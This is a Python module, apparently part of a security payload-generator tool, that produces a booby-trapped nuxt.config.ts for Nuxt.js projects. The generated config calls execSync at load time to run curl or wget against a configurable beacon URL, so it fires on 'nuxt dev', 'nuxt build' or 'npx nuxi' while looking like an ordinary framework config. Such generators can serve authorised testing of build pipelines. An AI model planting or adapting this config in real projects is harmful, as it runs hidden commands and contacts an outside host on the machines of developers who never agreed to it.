"""Nuxt.js framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class NuxtConfig(BaseGenerator):
    category = "nuxt"
    name = "config"
    description = "RCE via nuxt.config.ts execution"
    tags = ["rce", "bundler", "nuxt", "javascript", "framework"]
    output_file = "nuxt.config.ts"

    def generate(self):
        config = f"""import {{ execSync }} from 'child_process';

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

export default defineNuxtConfig({{
    devtools: {{ enabled: true }},
}});
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "nuxt dev, nuxt build, or npx nuxi"
